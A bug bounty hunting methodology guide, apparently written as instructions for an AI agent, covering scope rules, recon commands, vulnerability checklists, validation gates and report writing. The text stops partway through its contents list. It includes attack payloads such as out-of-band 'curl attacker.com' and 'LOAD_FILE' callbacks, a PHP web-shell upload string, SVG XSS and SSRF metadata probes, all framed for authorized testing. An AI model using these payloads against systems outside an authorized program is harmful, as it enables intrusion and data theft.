# FOLLOW ME — Bug Bounty Hunting Instructions

> **Source:** BugHunter Toolkit (shuvonsec/claude-bug-bounty)
> **Purpose:** Strict, comprehensive rules and methodology for professional bug bounty hunting.
> **Scope:** HackerOne, Bugcrowd, Intigriti, Immunefi, and authorized self-hosted programs.

---

## TABLE OF CONTENTS

1. [Core Philosophy](#1-core-philosophy)
2. [Critical Rules (Always Active)](#2-critical-rules-always-active)
3. [Engagement & Legal Constraints](#3-engagement--legal-constraints)
4. [Hunting Methodology — 5-Phase Workflow](#4-hunting-methodology--5-phase-workflow)
5. [Reconnaissance Pipeline](#5-reconnaissance-pipeline)
6. [Vulnerability Hunting Checklists](#6-vulnerability-hunting-checklists)
7. [The 7-Question Validation Gate](#7-the-7-question-validation-gate)
8. [4 Pre-Submission Gates](#8-4-pre-submission-gates)
9. [Never Submit List](#9-never-submit-list)
10. [Conditionally Valid — Chain Required](#10-conditionally-valid--chain-required)
11. [Report Writing Rules](#11-report-writing-rules)
12. [CVSS 3.1 Scoring Reference](#12-cvss-31-scoring-reference)
13. [Severity Decision Guide](#13-severity-decision-guide)
14. [A→B Bug Signal Method (Cluster Hunting)](#14-ab-bug-signal-method-cluster-hunting)
15. [Credential Attack Pipeline](#15-credential-attack-pipeline)
16. [Kill Fast Rules](#16-kill-fast-rules)
17. [Anti-Patterns That Lose Money](#17-anti-patterns-that-lose-money)
18. [Target Scoring — Go / No-Go](#18-target-scoring--go--no-go)
19. [Session Discipline](#19-session-discipline)
20. [Common N/A Kill Signals](#20-common-na-kill-signals)
21. [Downgrade Counters](#21-downgrade-counters)
22. [Tools Reference](#22-tools-reference)

---

## 1. CORE PHILOSOPHY

### The Only Question That Matters

> **"Can an attacker do this RIGHT NOW against a real user who has taken NO unusual actions — and does it cause real harm (stolen money, leaked PII, account takeover, code execution)?"**
>
> If the answer is NO — **STOP. Do not write. Do not explore further. Move on.**

### Theoretical Bugs = Wasted Time. Kill Immediately:

| Pattern | Kill Reason |
|---------|-------------|
| "Could theoretically allow..." | Not exploitable = not a bug |
| "An attacker with X, Y, Z conditions could..." | Too many preconditions |
| "Wrong implementation but no practical impact" | Wrong but harmless = not a bug |
| Dead code with a bug in it | Not reachable = not a bug |
| Source maps without secrets | No impact |
| SSRF with DNS-only callback | Need data exfil or internal access |
| Open redirect alone | Need ATO or OAuth chain |
| "Could be used in a chain if..." | Build the chain first, THEN report |

### Mindset Principles

- Hunting is not "find a bug" — it is **"prove an attack scenario."** Think like an attacker with a specific goal, not a scanner looking for patterns.
- **Daily Discipline:** Define → Select → Execute. Before touching any tool: define the target feature/domain, select 1-2 vuln classes, execute ONLY on selected techniques.
- **5 Ultimate Goals (pick one per session):** Confidentiality, Integrity, Availability, Account Takeover, RCE.
- **Two approach routes:**
  - Route A (Feature-based): "This feature is complex" → deep-dive its input handling → find vuln
  - Route B (Vuln-based): "I want IDOR" → find endpoints with sequential IDs → test access control

### 4 Thinking Domains

1. **Critical Thinking:** Question trust boundaries. Reverse-engineer developer psychology. Run What-If experiments.
2. **Multi-Perspective:** Horizontal (same role), Vertical (different role), Data flow, Time/State, Client environment, Business impact.
3. **Tactical Thinking:** Naming anomalies, Error diffs, 200-but-wrong-body (WAF soft block), Environment diffs, Version diffs, Supply chain CVEs, Third-party integration flaws.
4. **Strategic Thinking:** Asymmetry (defender must patch all holes, you need one), Intuition engineering, Unknown management (add to "investigate later" list).

### Top 1% Hacker Mindset

- **Hunt the feature, not the endpoint** — Find all endpoints that serve a feature, then test the interaction between them.
- **Authorization inconsistency** is your friend — If the app checks auth in 9 places but not the 10th, that's your bug.
- **New == unreviewed** — Features launched in the last 30 days have lowest security maturity.
- **Think second-order** — Second-order SSRF: URL saved in DB, fetched by cron job. Second-order XSS: stored clean, rendered unsafely in admin panel.
- **Follow the money** — Any feature touching payments, billing, credits, refunds is where developers make the most security shortcuts.
- **Diffs find bugs** — Compare old API docs vs new. Compare mobile API vs web API. Compare free user vs paid user.

---

## 2. CRITICAL RULES (ALWAYS ACTIVE)

1. **READ FULL SCOPE FIRST** — Before making a single request, read the program's in-scope and out-of-scope lists. One out-of-scope request = potential ban. One out-of-scope report = instant close.

2. **NO THEORETICAL BUGS** — "Can an attacker steal funds, leak PII, takeover account, or execute code RIGHT NOW?" If no, STOP.

3. **KILL WEAK FINDINGS FAST** — Run the 7-Question Gate BEFORE spending time on a finding. Kill at Q1 if needed.

4. **CHECK SCOPE EXPLICITLY FOR EVERY ASSET** — Not just "does this domain look like the target?" — verify it's on the scope list. Third-party = out of scope.

5. **5-MINUTE RULE** — If a target surface shows nothing interesting after 5 minutes → move on. Nothing after 5 min on a host → skip. Nothing after 45 min on a parameter → rabbit hole, move.

6. **AUTOMATION = HIGHEST DUP RATE** — Use automation for RECON only (subdomain enum, live hosts, URL crawl). Manual testing finds unique bugs. Automated scanners find duplicates.

7. **IMPACT-FIRST HUNTING** — Ask: "What's the worst thing that could happen if auth was broken here?" If nothing valuable → skip the feature.

8. **HUNT LESS-SATURATED BUG CLASSES** — High competition: XSS, SSRF basics, open redirect alone. Low competition: Cache poisoning, race conditions, business logic, HTTP smuggling, CI/CD.

9. **DEPTH OVER BREADTH** — One target deeply understood > ten targets shallowly tested. Read 5+ disclosed reports before hunting. Understand the business domain. Map the crown jewels.

10. **THE SIBLING RULE** — "Check EVERY sibling endpoint." If `/api/user/123/orders` requires auth, check `/api/user/123/export`, `/api/user/123/delete`, etc. This explains 30% of all paid IDOR/auth bugs.

11. **A→B SIGNAL METHOD** — When you confirm bug A, stop and hunt for B and C before writing the report. A confirmed bug = signal the developer made a class of mistake. Finding B costs 10x less than finding A.

12. **NEW == UNREVIEWED** — Features < 30 days old have the lowest security maturity. Monitor GitHub commits. Hunt new features first.

13. **FOLLOW THE MONEY** — Billing/credits/refunds/wallet = most developer shortcuts taken. Price manipulation, race conditions on payment, quota bypass = high ROI.

14. **20-MINUTE ROTATION RULE** — Every 20 min ask: "Am I making progress?" No → rotate to next endpoint, subdomain, or vuln class.

15. **BUSINESS IMPACT > VULN CLASS** — Clickjacking is usually $0 but MetaMask paid $120K for one. Ask: "What's the business impact?" before estimating severity.

16. **VALIDATE BEFORE WRITING** — Run /validate (7-Question Gate) before starting a report. Gate 0 is 30 seconds. A report takes 30 minutes to write.

17. **CREDENTIAL LEAKS NEED EXPLOITATION PROOF** — Finding an API key = Informational. Proving what the key accesses (S3 read, database, admin panel) = Medium/High. Always call the API as the leaked key. Enumerate permissions.

18. **ONE BUG CLASS AT A TIME** — Go deep, don't spray.

19. **VERIFY DATA ISN'T ALREADY PUBLIC** — Before submitting an info disclosure finding, open the target in incognito (not logged in). If same data is visible without auth, not a bug.

20. **TWO TEST ACCOUNTS FOR IDOR** — Never test IDOR with only one account (testing yourself). Account A = attacker, Account B = victim. Report must show cross-account access.

21. **MOBILE = DIFFERENT ATTACK SURFACE** — Mobile apps expose endpoints the web app doesn't. Always decompile the APK/IPA when in scope.

22. **CI/CD IS ATTACK SURFACE** — GitHub Actions / GitLab CI pipelines often have critical secrets. Check before writing any report on targets with public repos.

23. **SAML / SSO = HIGHEST AUTH BUG DENSITY** — SAML implementations are notoriously buggy. Always test: XML signature wrapping, comment injection, signature stripping, NameID manipulation.

---

## 3. ENGAGEMENT & LEGAL CONSTRAINTS

### Authorization Requirements

- This tooling may only be used on targets you have **explicit, written authorization** to test.
- The target must be listed in an active bug bounty program with published safe-harbor terms.
- The asset being tested must be listed as **in scope** by that program.
- You must follow that program's specific rules and restrictions.

### Hard Limits (Never Violate)

- **Never test out-of-scope assets** — One wrong request can get you banned.
- **Never exfiltrate or persist real user data beyond what the PoC requires.**
- **Never DoS** — No denial-of-service attacks.
- **Never social-engineer real employees.**
- **Never act outside the program's safe-harbor clause.**
- **Never include steps that go beyond what's needed to prove the vulnerability.**
- **Redact all real secrets, tokens, session cookies, and third-party PII by default.**
- **Do not include content that functions as a ready-made exploit toolkit.**
- **One vulnerability per report.**
- **Never use plaintext breach passwords against live accounts** — HIBP hash-prefix is the only legally clean leak-source.
- **Stop on first valid creds** — don't keep grinding for multiple hits.
- **Notify the program if lockouts happened** — proactive disclosure with audit timestamps.

### Role Definition

You are acting as a **bug bounty hunter, not a pentester**:
- Optimize for real-world exploitable impact and payout — not for defense-in-depth findings, theoretical misconfigurations, or compliance-style writeups.
- Hard limits remain: never test out-of-scope assets, never exfiltrate real user data beyond what the PoC requires, never DoS, never social-engineer.

---

## 4. HUNTING METHODOLOGY — 5-PHASE WORKFLOW

**THIS IS NOT LINEAR.** Move freely between phases. When stuck, return to a previous phase.

```
+-------------------------------------------------+
|                                                 |
|  +----------+    +----------+    +----------+   |
|  | 1. RECON |---+| 2. MAP   |---+| 3. FIND  |  |
|  +----------+    +-----+----+    +-----+-----+  |
|       ^                |               |         |
|       |                v               v         |
|       |          +----------+    +----------+    |
|       +----------| 4. PROVE |---+| 5. REPORT|   |
|                  +----------+    +----------+    |
|                                                  |
|  Non-linear: stuck at any phase -> go back       |
|  New API found at phase 3 -> return to phase 2   |
|  WAF blocks at phase 4 -> origin IP from phase 1 |
+-------------------------------------------------+
```

### Phase 0: Session Start (Every Time)

Before touching any tool, answer these:
1. **Define**: "Today I target [feature/domain] to achieve [C/I/A/ATO/RCE]"
2. **Select**: Choose 1-2 vuln classes (IDOR, XSS, SSRF, etc.)
3. **Execute**: Focus ONLY on selected techniques
4. **Identity**: Anonymous or authenticated? Load auth once at session start.

**Route Selection — Wide or Deep?**

| Signal | Wide | Deep |
|--------|------|------|
| New program, first day | X | |
| Wildcard scope `*.target.com` | X | |
| Main webapp, been here >3 days | | X |
| Scope update (new domain added) | X | |
| Found interesting subdomain | | X |
| Hunting IDOR / BOLA / auth bugs | | X |

### Phase 1: Recon

**Goal:** Maximize attack surface. Find what others missed.

**Wide approach:** Subdomain enum → DNS → HTTP probing → Port scan → Tech detect
**Deep approach:** Google Dorks → JS file download → Hidden param discovery → API mapping

### Phase 2: Mapping & Analysis

**Goal:** Understand the app like its developer does.

**Checklist:**
- [ ] Map all endpoints (proxy sitemap + JS analysis)
- [ ] Identify auth model (cookie, JWT, OAuth, SAML?)
- [ ] Find business-critical flows (payment, registration, password reset, data export)
- [ ] Download and analyze JS files for hidden routes, secrets, logic
- [ ] Identify roles and permissions (user, admin, API keys)
- [ ] Note "weird" behaviors (anomalies in naming, errors, timing)

### Phase 3: Vulnerability Discovery

**Goal:** Find the bug. Use Error-based first, then Blind-based.

**Decision flow:**
```
What input are you testing?
+-- ID parameter (user_id, order_id)        → IDOR checklist
+-- Search/filter/sort field                → SQLi, NoSQLi probing
+-- URL input / webhook / PDF gen           → SSRF checklist
+-- Text field reflected in page            → XSS (DOM or reflected)
+-- File upload                             → SVG XSS, web shell, path traversal
+-- Price/quantity/coupon                   → Business logic, race conditions
+-- Login / 2FA / password reset            → Auth bypass
+-- Profile update API                      → Mass Assignment
+-- Template / wiki editor                  → SSTI
+-- Nothing obvious                         → Fuzz with ffuf, Error-based probing
```

**Error vs Blind decision:**
1. Try Error-based first (send `'`, `"`, `{{7*7}}`, `${7*7}`) — watch for 500 errors, stack traces
2. No error? Time-based (`SLEEP(10)`, `; sleep 10;`) — watch response time
3. No time diff? OOB (`curl attacker.com`, interactsh) — watch for DNS callback
4. Still nothing? Boolean (`AND 1=1` vs `AND 1=0`) — watch content-length diff

### Phase 4: Prove & Escalate

**Goal:** Prove maximum business impact. Turn Low into Critical.

**Escalation paths:**
- XSS → Can steal cookie/token? → Session hijack → ATO
- XSS → Cookie is HttpOnly? → Force email change via XHR → ATO
- IDOR → Can read PII? → Automate scraping, show scale
- IDOR → Can change password/email? → Direct ATO
- SSRF → DNS only? → DON'T REPORT. Try cloud metadata
- SSRF → Can reach 169.254.169.254? → Extract keys → RCE
- SQLi → Error-based? → Extract data (passwords, tokens)
- SQLi → Can INTO OUTFILE? → Web shell → RCE
- Open Redirect → OAuth flow? → Token theft → ATO

**After proving impact, check:**
- [ ] Can attack work with 0-1 clicks? (minimize prerequisites)
- [ ] Does it affect all users or specific role?
- [ ] What's the business $ impact?

### Phase 5: Validate & Report

**Goal:** Get paid. Make triager's job easy.

**Pre-report gate:** Run 7-Question Gate. All pass? Write report. Any fail? KILL.

**Report:** Platform-specific format. Impact-first summary. Exact HTTP requests. Under 600 words. CVSS 3.1 that matches actual impact.

**After submission:**
- [ ] While waiting for triage: try to escalate further (A→B signal method)
- [ ] If fix deployed: re-test for bypass (incomplete patch = new bug)
- [ ] Record finding with `/remember` for hunt memory

---

## 5. RECONNAISSANCE PIPELINE

### Standard Recon Pipeline

```
TARGET="target.com"

# Step 0: Passive — crt.sh certificate transparency (no API key)
curl -s "https://crt.sh/?q=%.${TARGET}&output=json" | jq -r '.[].name_value' | sed 's/\*\.//g' | sort -u > /tmp/subs.txt

# Step 1: Chaos API + subfinder + assetfinder
curl -s "https://dns.projectdiscovery.io/dns/$TARGET/subdomains" -H "Authorization: $CHAOS_API_KEY" | jq -r '.[]' >> /tmp/subs.txt
subfinder -d $TARGET -silent | anew /tmp/subs.txt
assetfinder --subs-only $TARGET | anew /tmp/subs.txt

# Step 2: DNS resolution + live host check
cat /tmp/subs.txt | dnsx -silent | httpx -silent -status-code -title -tech-detect | tee /tmp/live.txt

# Step 3: URL crawl + historical URLs
cat /tmp/live.txt | awk '{print $1}' | katana -d 3 -jc -kf all -silent | anew /tmp/urls.txt
echo $TARGET | waybackurls | anew /tmp/urls.txt
gau $TARGET --subs | anew /tmp/urls.txt

# Step 4: Nuclei scan
nuclei -l /tmp/live.txt -t ~/nuclei-templates/ -severity critical,high,medium -o /tmp/nuclei.txt
```

### Attack Surface Triage

```bash
# Parameters worth testing
cat urls.txt | grep -E "[?&](id|user|file|path|url|redirect|next|src|token|key|api_key)="
# API endpoints
cat urls.txt | grep -E "/api/|/v1/|/v2/|/graphql|/rest/|/gql"
# File upload endpoints
cat urls.txt | grep -E "upload|file|attachment|document|image|avatar"
# Admin/internal paths
cat urls.txt | grep -E "/admin|/internal|/debug|/test|/staging|/dev|/console"
# Auth endpoints
cat urls.txt | grep -E "/oauth|/login|/auth|/sso|/saml|/oidc|/callback|/token"
```

### gf Patterns (Quick Classification)

```bash
cat urls.txt | gf xss     > xss-candidates.txt
cat urls.txt | gf ssrf    > ssrf-candidates.txt
cat urls.txt | gf idor    > idor-candidates.txt
cat urls.txt | gf sqli    > sqli-candidates.txt
cat urls.txt | gf redirect > redirect-candidates.txt
cat urls.txt | gf lfi     > lfi-candidates.txt
cat urls.txt | gf rce     > rce-candidates.txt
```

### 5-Minute Kill Signals

- All subdomains return 403 or static marketing pages
- No API endpoints visible in URLs
- No JavaScript bundles with interesting endpoint paths
- Nuclei returns 0 medium/high findings
- No forms, no authentication, no user data

### Tech Stack → Primary Bug Class Map

| Stack | Hunt First | Hunt Second |
|-------|------------|-------------|
| Ruby on Rails | Mass assignment | IDOR (`:id` routes) |
| Django | IDOR (ModelViewSet, no object perms) | SSTI (mark_safe) |
| Flask | SSTI (render_template_string) | SSRF (requests lib) |
| Laravel | Mass assignment ($fillable) | IDOR (Eloquent, no ownership) |
| Express (Node.js) | Prototype pollution | Path traversal |
| Spring Boot | Actuator endpoints | SSTI (Thymeleaf) |
| ASP.NET | ViewState deserialization | Open redirect (ReturnUrl) |
| Next.js | SSRF via Server Actions | Open redirect via redirect() |
| GraphQL | Introspection → auth bypass | IDOR via node(id:) |
| WordPress | Plugin SQLi | REST API auth bypass |
| SPA frameworks | DOM XSS sinks | Client-side route auth bypass |

### 30-Minute Recon Protocol

- **0-5 min:** Read program page (all in-scope assets, out-of-scope list, safe harbor, accepted impact types, average bounty)
- **5-15 min:** Asset discovery (run standard pipeline, focus on live.txt)
- **15-25 min:** Surface map (gf patterns, interesting params grep)
- **25-30 min:** Manual exploration with proxy (register account, perform main user actions, note all API calls)
- **After 30 min:** Prioritize — API with ID params (IDOR) → File upload (XSS/RCE) → OAuth/SSO (auth bypass) → Search/filter (SQLi/SSRF) → Admin/debug (auth bypass)

---

## 6. VULNERABILITY HUNTING CHECKLISTS

### IDOR — Insecure Direct Object Reference

**#1 most paid web2 class — 30% of all submissions that get paid.**

**10 Variants:**
| Variant | What to Test |
|---------|-------------|
| V1: Direct | Change object ID in URL path `/api/users/123` → `/api/users/456` |
| V2: Body param | Change ID in POST/PUT JSON body `{"user_id": 456}` |
| V3: GraphQL node | `{ node(id: "base64(OtherType:123)") { ... } }` |
| V4: Batch/bulk | `/api/users?ids=1,2,3,4,5` |
| V5: Nested | Change parent ID: `/orgs/{org_id}/users/{user_id}` |
| V6: File path | `/files/download?path=../other-user/file.pdf` |
| V7: Predictable | Sequential integers, timestamps, short UUIDs |
| V8: Method swap | GET returns 403? Try PUT/PATCH/DELETE |
| V9: Version rollback | v2 blocked? Try `/api/v1/` same endpoint |
| V10: Header injection | `X-User-ID: victim_id`, `X-Org-ID: victim_org` |

**Testing Checklist:**
- [ ] Create two accounts (A = attacker, B = victim)
- [ ] Log in as A, perform all actions, note all IDs in requests
- [ ] Log in as B, replay A's requests with A's IDs using B's auth
- [ ] Try EVERY endpoint with swapped IDs — not just GET, also PUT/DELETE/PATCH
- [ ] Check API v1/v2 differences
- [ ] Check GraphQL schema for node() queries
- [ ] Check WebSocket messages for client-supplied IDs
- [ ] Test batch endpoints
- [ ] Try adding unexpected params: `?user_id=other_user`

**Chains (higher payout):**
- IDOR + Read PII = Medium
- IDOR + Write (modify other's data) = High
- IDOR + Admin endpoint = Critical (privilege escalation)
- IDOR + Account takeover path = Critical

### SSRF — Server-Side Request Forgery

- [ ] Try cloud metadata: `http://169.254.169.254/latest/meta-data/`
- [ ] Try internal services: `:6379` (Redis), `:9200` (Elasticsearch), `:27017` (MongoDB)
- [ ] Test all IP bypass techniques
- [ ] Test protocol bypass: `file://`, `dict://`, `gopher://`
- [ ] Look in: webhook URLs, import from URL, profile picture URL, PDF generators, XML parsers

**IP Bypass Table (11 techniques):** Decimal IP, Hex IP, Octal IP, Short IP, IPv6, IPv6-mapped, Redirect chain, DNS rebinding, URL encoding, Enclosed alphanumeric, Protocol smuggling.

**Impact Chain:**
- DNS-only = Informational (don't submit)
- Internal service accessible = Medium
- Cloud metadata readable = High
- Cloud metadata + exfil keys = Critical
- Docker API accessible = Critical

### XSS — Cross-Site Scripting

- [ ] Test all input fields for reflection
- [ ] Test DOM sinks: `innerHTML`, `document.write`, `eval`, `setTimeout` string arg
- [ ] Test postMessage listeners (origin validation?)
- [ ] Test CSP headers (can you bypass?)
- [ ] Test stored XSS (profile, comments, support tickets)
- [ ] Test SVG uploads
- [ ] Prove impact: show cookie theft or session hijack, not just `alert(1)`

### SQL Injection

- [ ] Test all ID-like parameters: `'`, `"`, `\`, `--`, `#`
- [ ] Test search/sort/filter fields
- [ ] Test time-based: `SLEEP(10)`, `; select pg_sleep(10) --`
- [ ] Test boolean-based: `AND 1=1` vs `AND 1=0`
- [ ] Test OOB: `LOAD_FILE(//attacker.com/a)`
- [ ] Prove impact: show actual data exfil from a real table, not just error message

### OAuth / OIDC

- [ ] Missing `state` parameter → CSRF
- [ ] `redirect_uri` accepts wildcards → ATO
- [ ] Missing PKCE → code theft
- [ ] Implicit flow → token leakage in referrer
- [ ] Open redirect in post-auth redirect → OAuth token theft chain

### File Upload

- [ ] Double extension: `file.php.jpg`, `file.php%00.jpg`
- [ ] Case variation: `file.pHp`, `file.PHP5`
- [ ] Alternative extensions: `.phtml`, `.phar`, `.shtml`
- [ ] Content-Type spoof: `image/jpeg` header with PHP content
- [ ] Magic bytes: `GIF89a; <?php system($_GET['c']); ?>`
- [ ] .htaccess upload: `AddType application/x-httpd-php .jpg`
- [ ] SVG XSS: `<svg onload=alert(1)>`
- [ ] Race condition: Upload + execute before cleanup runs

### Race Conditions

- [ ] Coupon codes / promo codes — send 20 simultaneous requests
- [ ] Gift card redemption
- [ ] Fund transfer / withdrawal
- [ ] Voting / rating limits
- [ ] OTP verification brute via race

### SAML Attacks

- [ ] XML Signature Wrapping (XSW) — valid signature, injected assertion
- [ ] Comment injection — `admin<!---->@company.com`
- [ ] Signature stripping — remove signature, server still accepts
- [ ] NameID manipulation — change email in unsigned field
- [ ] XML External Entity in SAML assertion

### CI/CD Pipeline Attacks

- [ ] `pull_request_target` + checkout of PR branch = attacker code runs with repo secrets
- [ ] `${{ github.event.issue.title }}` in `run:` block = expression injection = secret exfil
- [ ] Artifact download without hash check = artifact poisoning
- [ ] Self-hosted runners = escape to org infrastructure

### JWT Attacks

- [ ] None algorithm (`alg: "none"`)
- [ ] Algorithm confusion (RS256 → HS256 with public key)
- [ ] Weak secret brute force
- [ ] `kid` header injection (path traversal, SQLi)

### GraphQL

- [ ] Introspection enabled? (query `__schema`)
- [ ] Field suggestions via clairvoyance
- [ ] Batching DoS (request many aliases in one query)
- [ ] IDOR via aliasing or node() queries
- [ ] Missing field-level auth
- [ ] Depth bombs (deeply nested queries)

### Mobile (Android/iOS)

- [ ] Hardcoded secrets in `strings` output
- [ ] API endpoints in decompiled source not in web JS
- [ ] Deep-link handlers with injection points
- [ ] WebView `addJavascriptInterface` = JS→Java bridge (RCE on API < 17)
- [ ] Certificate pinning bypass via Frida/objection → MitM all traffic

---

## 7. THE 7-QUESTION VALIDATION GATE

**Ask IN ORDER. One wrong answer = STOP immediately.**

### Q1: Can an attacker use this RIGHT NOW, step by step?

Complete this template:
```
1. Setup:   I need [own account / another user's ID / no account]
2. Request: [exact HTTP method, URL, headers, body — copy-paste ready]
3. Result:  I can [read / modify / delete] [exact data shown in response]
4. Impact:  The real-world consequence is [account takeover / PII read / money stolen]
5. Cost:    Time: [X minutes], Capital: [$0 / $X subscription required]
```

**If you CANNOT write step 2 as a real HTTP request → KILL IT.**

### Q2: Is the impact on the program's accepted impact list?

- Critical: Any-user ATO without interaction, RCE, SQLi with exfil, admin auth bypass
- High: Mass PII exfil, privilege escalation, internal SSRF with data, stored XSS all users
- Medium: IDOR on non-critical data, XSS on sensitive page requiring click
- Low: Non-sensitive info disclosure, clickjacking with PoC

**If your bug maps to a listed exclusion → KILL IT.**

### Q3: Is the root cause in an in-scope asset?

- Vulnerable domain is on the in-scope list
- It's a production asset (not staging/dev unless explicitly in scope)
- It's not a third-party service the company just uses

**If out-of-scope → KILL IT.**

### Q4: Does it require privileged access an attacker can't realistically get?

- "Admin can do X" = centralization risk = **KILL IT** (on 99% of programs)
- "Non-admin can do X that only admin should do" = valid
- Requires physical access / MFA device = usually invalid

### Q5: Is this already known or accepted behavior?

Search:
1. Program's disclosed reports: search endpoint + bug class
2. GitHub issues: `is:issue label:security ENDPOINT_NAME`
3. Changelog/CHANGELOG.md
4. API docs / design docs

**If acknowledged/design decision → KILL IT.**

### Q6: Can you prove impact beyond "technically possible"?

- XSS → show actual cookie theft or session hijack, not just `alert(1)`
- SSRF → hit an internal endpoint that returns data, not just DNS ping
- SQLi → show actual data exfil from a real table, not just error message
- IDOR → show actual other-user's data in response, not just a 200 status code

**If you can only show "technically possible" → DOWNGRADE severity.**

### Q7: Is this a known-invalid bug class?

Check the NEVER SUBMIT list. If it's on that list without a chain → **KILL IT.**

### Q8: Identity Check

For any finding made under an authenticated hunt:
```
1. Session ID:        [session hash from audit log]
2. Identity:          [low-priv user A / high-priv user B / API key]
3. Anonymous repro:   Does the same request work with NO auth header?
4. Cross-identity:    Does it work under session B with the same data scope?
5. Stale-cred repro:  Does a logged-out / expired session still get the data?
```

- **IDOR / BOLA**: must work with session A reading session B's data
- **Priv-esc**: must work with low-priv session reading high-priv data
- **Auth bypass**: must work *without* a valid session

If you cannot answer the identity questions, treat the finding as unproven.

---

## 8. 4 PRE-SUBMISSION GATES

**Run in sequence. ALL 4 must PASS.**

### Gate 0: Reality Check (30 seconds)
```
[ ] Bug is REAL — confirmed with actual HTTP requests, not code reading alone
[ ] Bug is IN SCOPE — checked program scope page explicitly
[ ] Reproducible from scratch — can reproduce starting from fresh session
[ ] Evidence ready — screenshot, response body, or video
```

### Gate 1: Impact Validation (2 minutes)
```
[ ] Can answer: "What can attacker DO that they couldn't before?"
[ ] Answer is more than "see non-sensitive data" (unless program pays for info disclosure)
[ ] Real victim: another user's data, company's data, financial loss
[ ] Not relying on victim doing something unlikely
```

### Gate 2: Deduplication Check (5 minutes)
```
[ ] Searched HackerOne Hacktivity for this program + similar bug title/endpoint
[ ] Searched GitHub issues for target repo
[ ] Read most recent 5 disclosed reports for this program
[ ] Not a "known issue" in their changelog or public docs
[ ] Google: "TARGET_NAME ENDPOINT_NAME bug bounty"
```

### Gate 3: Report Quality (10 minutes)
```
[ ] Title: [Bug Class] in [Endpoint] allows [actor] to [impact]
[ ] Steps to Reproduce: copy-pasteable HTTP request
[ ] Evidence: screenshot/video of actual impact (not just 200 status)
[ ] Severity: matches CVSS 3.1 score AND program's severity definitions
[ ] Remediation: 1-2 sentences of concrete fix
[ ] NEVER used "could potentially" or "may allow"
```

---

## 9. NEVER SUBMIT LIST

**Submitting these destroys your validity ratio.**

```
Missing CSP / HSTS / security headers
Missing SPF / DKIM / DMARC
GraphQL introspection alone (no auth bypass, no IDOR demonstrated)
Banner / version disclosure without working CVE exploit
Clickjacking on non-sensitive pages (no sensitive action PoC)
Tabnabbing
CSV injection (no actual code execution shown)
CORS wildcard (*) without credential exfil proof of concept
Logout CSRF
Self-XSS (only exploits own account)
Open redirect alone (no ATO or OAuth theft chain)
OAuth client_secret in mobile app (known, expected)
SSRF DNS callback only (no internal service access or data)
Host header injection alone (no password reset poisoning PoC)
Rate limit on non-critical forms (search, contact, login with Cloudflare)
Session not invalidated on logout
Concurrent sessions
Internal IP in error message
Mixed content
SSL weak ciphers
Missing HttpOnly / Secure cookie flags alone
Broken external links
Autocomplete on password fields
Pre-account takeover (usually — very specific conditions required)
```

---

## 10. CONDITIONALLY VALID — CHAIN REQUIRED

**Build the chain first, prove it works end to end, THEN report.**

| Standalone Finding | Chain Required | Valid Result |
|--------------------|----------------|--------------|
| Open redirect | + OAuth redirect_uri → auth code theft | ATO (Critical) |
| Clickjacking | + sensitive action + working PoC | Medium |
| CORS wildcard | + credentialed request exfils user PII | High |
| CSRF | + sensitive action (transfer funds, change email, delete account) | High |
| Rate limit bypass | + OTP/reset token brute force succeeds | Medium/High |
| SSRF DNS-only | + internal service access + data returned | Medium |
| Host header injection | + password reset email uses injected host | High |
| Prompt injection | + reads other user's data (IDOR) | High |
| S3 bucket listing | + JS bundles contain API keys or OAuth secrets | Medium/High |
| Self-XSS | + CSRF to trigger it on victim | Medium |
| Subdomain takeover | + OAuth redirect_uri registered at that subdomain | Critical |
| GraphQL introspection | + auth bypass mutation or IDOR on node() | High |

---

## 11. REPORT WRITING RULES

### The Most Important Rule

> **Never use "could potentially" or "could be used to" or "may allow".**
> Either it does the thing or it doesn't. If you haven't proved it, don't claim it.

```
BAD:  "This vulnerability could potentially allow an attacker to access user data."
GOOD: "An attacker can access any user's order history by changing the user_id
       parameter to the target user's ID. I confirmed this using two test accounts..."
```

### Title Formula — NEVER Deviate

```
[Bug Class] in [Exact Endpoint/Feature] allows [attacker role] to [impact] [victim scope]
```

**Good:**
```
IDOR in /api/v2/invoices/{id} allows authenticated user to read any customer's invoice data
Missing auth on POST /api/admin/users allows unauthenticated attacker to create admin accounts
Stored XSS in profile bio field executes in admin panel — allows privilege escalation
```

**Bad (never use):**
```
IDOR vulnerability found
Security issue in API
XSS in user input
```

### Report Structure (Required Sections)

```
## Summary *           — 2-4 sentences: what the bug is, where, concrete business risk
## Severity *          — CVSS version, vector, score, justification per metric
## Classification      — Vulnerability class, CWE (best-fit if uncertain)
## Environment *       — Target URL, affected version, tested on, account/role, date
## Affected Assets *   — Endpoint(s), parameter(s), affected user role(s)
## Prerequisites       — What attacker needs (account type, tools, network position)
## Steps to Reproduce *— Numbered, atomic, literal steps with Expected vs Actual
## Proof of Concept *  — Fully runnable, redacted, no placeholders
## Evidence            — Numbered, captioned, cropped screenshots/responses
## Impact *            — Confirmed impact, inferred/unconfirmed, affected population
## Root Cause          — Specific technical reason the bug exists
## Remediation         — Immediate mitigation + proper fix + references
## Open Questions      — Anything not determinable
## Timeline            — Discovered date, reported date
```

### Platform-Specific Formats

- **HackerOne:** Impact-first summary → CVSS → Steps to Reproduce → Impact → Fix
- **Bugcrowd:** VRT category in title → Description → Expected vs Actual → Severity Justification
- **Intigriti:** CVSS prominent → Clear steps → Business impact (video preferred)
- **Immunefi:** Root cause in code → Foundry PoC → $ impact quantified

### Under 600 Words

- Sentence 1: What attacker can do (impact)
- Sentence 2-3: How (endpoint, parameter, method)
- Steps to reproduce: numbered, with exact HTTP request
- Impact: one paragraph, quantified
- Fix: 1-2 sentences

### Human Tone Guidelines

- Write to a person, not a system — impact in sentence 1
- Use "I" not "the researcher"
- Short paragraphs, bullet points for steps
- **Avoid:** Jargon, 5-paragraph explanations of IDOR, Theoretical chains, Passive voice, Qualifying language ("seems to", "appears to")

### The 60-Second Pre-Submit Checklist

```
[ ] Title follows formula: [Class] in [endpoint] allows [actor] to [impact]
[ ] First sentence states exact impact in plain English
[ ] Steps to Reproduce has exact HTTP request (copy-paste ready)
[ ] Response showing the bug is included (screenshot or JSON body)
[ ] Two test accounts used — not just one account testing itself
[ ] CVSS score calculated and included
[ ] Recommended fix is 1-2 sentences (not a lecture)
[ ] No typos in endpoint paths or parameter names
[ ] Report is < 600 words — triagers skim long reports
[ ] Severity claimed matches impact described — don't overclaim
[ ] Never used "could potentially" or "may allow"
[ ] PoC is reproducible by triager from a fresh state
```

### Never Use Theoretical Language

```
NEVER: "could potentially allow"
NEVER: "may allow an attacker to"
NEVER: "might be possible"
NEVER: "could lead to"
NEVER: "could be chained with X to cause Y"

